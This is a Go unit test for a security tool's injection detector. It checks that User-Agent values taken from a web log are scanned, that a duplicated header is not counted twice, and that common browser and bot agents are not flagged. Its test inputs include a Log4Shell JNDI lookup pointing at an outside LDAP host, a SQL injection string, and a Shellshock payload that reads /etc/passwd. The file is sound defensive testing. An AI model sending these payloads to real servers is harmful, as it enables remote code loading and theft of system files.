package injection

import (
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func TestProgramNameFromAWebLogIsChecked(t *testing.T) {
	s := New()
	s.patterns = compilePatterns()
	found := func(agent string, headers map[string]any) int {
		ev := core.NewSecurityEvent("nginx", "http_request", core.SeverityInfo, "GET / 200")
		ev.UserAgent = agent
		ev.Details["path"] = "/"
		if headers != nil {
			ev.Details["headers"] = headers
		}
		n := 0
		for field, value := range extractScanFields(ev) {
			n += len(s.AnalyzeInput(value, field))
		}
		return n
	}
	for _, agent := range []string{"${jndi:ldap://x.example/a}", "' OR 1=1 --", "() { :; }; /bin/cat /etc/passwd"} {
		if found(agent, nil) == 0 {
			t.Errorf("missed in the log: %s", agent)
		}
	}
	if once, twice := found("", map[string]any{"User-Agent": "${jndi:ldap://x.example/a}"}), found("${jndi:ldap://x.example/a}", map[string]any{"User-Agent": "${jndi:ldap://x.example/a}"}); once != twice {
		t.Errorf("the same name in both places counts twice: %d and %d", once, twice)
	}
	for _, agent := range []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "curl/8.11.1", "Python-urllib/3.13",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
		"Dalvik/2.1.0 (Linux; U; Android 14; SM-S918B Build/UP1A.231005.007)", "okhttp/4.12.0", "kube-probe/1.31", "-", "ELB-HealthChecker/2.0",
		"Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)", "WordPress/6.7; https://shop.example",
	} {
		if n := found(agent, nil); n != 0 {
			t.Errorf("ordinary program reported: %s", agent)
		}
	}
}
